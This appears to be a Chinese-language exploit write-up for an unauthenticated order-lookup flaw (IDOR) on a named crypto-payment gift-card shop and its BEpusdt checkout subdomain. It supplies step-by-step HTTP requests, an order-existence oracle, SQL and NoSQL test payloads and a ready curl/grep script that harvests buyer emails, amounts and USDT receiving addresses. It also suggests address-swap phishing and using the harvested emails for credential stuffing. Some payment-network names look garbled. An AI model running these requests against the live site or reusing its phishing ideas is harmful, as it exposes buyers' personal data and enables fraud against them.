# aishop.homes 订单查询 / 支付详情面零鉴权 IDOR（tradeNo 直查，无归属校验）

## 适用产品 / 指纹

- 自研代充 / 兑换凭证商城（Express 渲染的传统多页站，nginx 前置），手机号/邮箱匿名建单，收银台由独立子域 `bepusdt.<主域>` 承担（BEpusdt 网关）。
- 指纹速判：
  - `GET /user/index/query?tradeNo=<不存在号>` → **HTTP 200**，正文含「订单不存在或订单号有误」，约 69.6KB。
  - `GET /user/index/query`（空参）→ **200**，约 69.5KB。
  - 命中号 → **200**，约 70.1KB，正文直接出现买家邮箱、商品名、金额、支付方式、订单状态。
  - `GET /pay/return?tradeNo=<号>` → 存在 **303**、不存在 **404**（存在性 oracle）。
  - 三个页面都不校验 Cookie / Authorization / 归属，只做 `tradeNo` 字符串等值精确匹配（服务端会 trim）。

- 订单号格式：`AI` + Unix **秒级**时间戳 + 6 位随机字符（例：`AI<10位秒>…<6位>`），可从支付链接、收银台 URL、客服截图、订单通知邮件、Referer、访问日志泄露。
- 收银台 trade_id 是另一套 18 位 base62（go-nanoid），不可枚举；但 `tradeNo`（order_id）可从 `bepusdt` 的 `POST /api/v1/pay/info` 交叉取得。

## 前置条件

1. 目标主站 443 可达，收银台子域可达（可选，用于交叉核对）。
2. **零账号 / 零 Cookie / 零 Authorization / 零签名**即可读取。
3. 已知一个真实 `tradeNo`（自建一笔最小额订单即可得到，无需付款；或从上述泄露面带出）。
4. curl 一律 `-sk --noproxy '*'` 直连。该类域流量通常不进平台代理录制，走代理会被边缘改写 / 截断，是最常见的假阴性来源。

## 步骤 0：自建被读取目标（零付款，只落到待支付态）

```http
POST /pay/start HTTP/1.1
Host: <MERCHANT_HOST>
Content-Type: application/x-www-form-urlencoded

commodityId=<在售商品ID>&email=<自建测试邮箱>&quantity=1&payType=usdt.trcontrol channel0
```

期望：`303` 跳转到 `https://bepusdt.<主域>/pay/checkout/<18位 trade_id>`，订单落库。

用收银台侧交叉核对订单号与金额（BEpusdt 同族接口，零凭据）：

```http
POST /api/v1/pay/info HTTP/1.1
Host: bepusdt.<主域>
Content-Type: application/json

{"trade_id":"<18位trade_id>"}
```

期望 200：

```json
{"data":{"order_id":"AI<10位秒><6位随机>","money":"<法币金额>","actual_amount":"<应付USDT>","status":1,"trade_type":"usdt.trcontrol channel0","token":"<USDT收款地址>"}}
```

## 步骤 1：核心证明——完全匿名读他人订单详情

```http
GET /user/index/query?tradeNo=<AI订单号> HTTP/1.1
Host: <MERCHANT_HOST>
（无 Cookie / 无 Authorization）
```

期望 200（约 70.1KB），正文渲染完整订单详情：

```
商户订单号   AI<10位秒><6位随机>
邮箱        <买家邮箱>            ← 明文 PII
商品        GPT PLUS 充值兑换凭证(IOS美区质保)   ← 商品名/规格
金额        ¥115
支付方式    USDT（TRcontrol channel0）
状态        支付确认中 / 待支付 / 已完成
```

页面导航区应显示「登录 / 创建账号」，这是**未认证**的直接视觉证据。

## 步骤 2：放大面——支付详情额外泄露收款地址与应付金额

```http
GET /pay/usdt?tradeNo=<AI订单号> HTTP/1.1
Host: <MERCHANT_HOST>
（无 Cookie）
```

期望 200（约 71.2KB），在上面的字段之外追加：

```
应付金额    ¥115 ≈ 17.28 USDT
币种 / 网络  USDT（TRcontrol channel0 或 bep20 等）
收款地址    <USDT 地址>
订单有效期  2026/11/11 23:59:27
```

该 `收款地址` 必须与 `bepusdt /api/v1/pay/info` 返回的 `data.token` **完全一致**——这一步同时完成「订单查询」与「收银台侧」的交叉验证，也是后面资金链对账的锚点。

## 步骤 3：存在性 oracle

```bash
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' "$H/pay/return?tradeNo=<真实号>"      # 303
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' "$H/pay/return?tradeNo=<伪造号>"      # 404
```

303 / 404 二值可直接判号真伪。配合订单号中**秒级时间戳**，可对某个时间窗内的订单做低速率存在性核对（但 6 位随机段仍不可穷举，别夸大）。

## 步骤 4：证明「无归属校验」而不是「读到自己的单」（必做）

三态对照，缺一不可：

| 场景 | 请求 | 期望 |
|---|---|---|
| 匿名读他人单 | 无 Cookie 的 `GET /user/index/query?tradeNo=<A 建的号>` | 200，订单详情完整 |
| 已登录账号读同一单 | 带 A 的 `JSESSIONID`/会话 Cookie 读**别人**的单 | 订单详情区**逐字段一致**，仅导航栏变成「我的账户/退出」 |
| 匿名读不存在的号 | `tradeNo=ZZZZ…` | 200，正文「订单不存在或订单号有误」，约 69.6KB |

第二行是定性关键：如果服务端做了属主过滤，登录会话读他人单应被拒或返回空；实测完全一致 ⇒ 服务端只做 `tradeNo` 精确匹配，**没有任何 owner / merchant / session 维度**。

## 阴性对照与「不是注入」的证明

同一 `tradeNo` 参数跑过完整注入矩阵，**全部阴性**，避免误报为 SQL 注入：

| 载荷 | 观测 |
|---|---|
| `AI…' AND '1'='1` / `AI…' AND '1'='2` | 两者均 200 / 69625B，正文同为「订单不存在或订单号有误」 |
| `AI…' SLEEP(3)--` 类时间盲 | 0.32s 返回，无延迟分叉 |
| UNION / NoSQL (`{$ne:null}`) / 数组对象 `tradeNo[]=` / 超长串 / 模板求值 | 响应同质、无报错、无分叉 |

结论：`tradeNo` 只做字符串等值精确匹配（且服务端 trim），本条是**纯归属校验缺陷（IDOR/BOLA）**，不是注入。后续遇到同族站可直接跳过注入维度，省时间。

## 影响边界（如实表述）

- 读到的字段：商户订单号、买家邮箱、商品名与规格、法币金额、支付方式、订单状态；`/pay/usdt` 再加应付 USDT 金额、收款地址、订单有效期。
- **读不到**：用户密码哈希、余额、完整用户库；兑换凭证正文（卡密/激活码）不在这两个页面里，需另行找交付面。
- 单次只能读一条已知 `tradeNo` 的记录，6 位随机段不可穷举，不构成批量导出。
- 对资金链路的价值：
  1. 把「订单 → 应付金额 → 收款地址 → 有效期」四元组完整还原，可用于对账差异判断；
  2. 可原样复制收银台页面做「替换收款地址」钓鱼（本页面本身就是零鉴权可渲染的真实订单详情）；
  3. 邮箱是账户枚举与撞库输入的来源（禁止用于口令强度验证）。

## 失败排查清单

| 现象 | 原因 |
|---|---|
| 返回代理错误页 / 空 body / TLS 断 | 走了平台或本机代理，必须 `--noproxy '*'` |
| 一直「订单不存在或订单号有误」 | tradeNo 抄错（大小写敏感、前缀 `AI`、总长度固定）、或订单已过期被清理 |
| 所有号都 200 且字节数一样 | 命中 SPA/模板回落，先跑步骤 0 的三态字节数对照 |
| 打到 `getgpt.homes`/主站而非 `bepusdt.<主域>` | 收银台是独立子域，`/api/v1/pay/info` 在主站上不存在 |
| 想批量枚举 | 6 位随机段，不可行；只能凭已泄露的 `tradeNo` 逐条读 |

## 复用脚本骨架

```bash
H='https://<MERCHANT_HOST>'; TN='<AI订单号>'
# 0) 三态基线
curl -sk --noproxy '*' -o /dev/null -w 'miss:%{http_code} %{size_download}B\n' "$H/user/index/query?tradeNo=ZZZZZZZZZZZZZZZZZZZZ"
curl -sk --noproxy '*' -o /dev/null -w 'empty:%{http_code} %{size_download}B\n' "$H/user/index/query"
# 1) 匿名读单
curl -sk --noproxy '*' "$H/user/index/query?tradeNo=$TN" -o q.html
grep -oE '[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+|¥[0-9.]+|支付确认中|待支付|已完成' q.html | sort -u
# 2) 支付详情（地址 + 应付 USDT）
curl -sk --noproxy '*' "$H/pay/usdt?tradeNo=$TN" -o usdt.html
grep -oE 'T[1-9A-HJ-NP-Za-km-z]{33}|0x[0-9a-fA-F]{40}|[0-9.]+ USDT' usdt.html | sort -u
# 3) 判据：q.html 有邮箱且 usdt.html 有地址 ⇒ IDOR 成立；并做步骤 0 的 miss 分支对照排除假阳性
```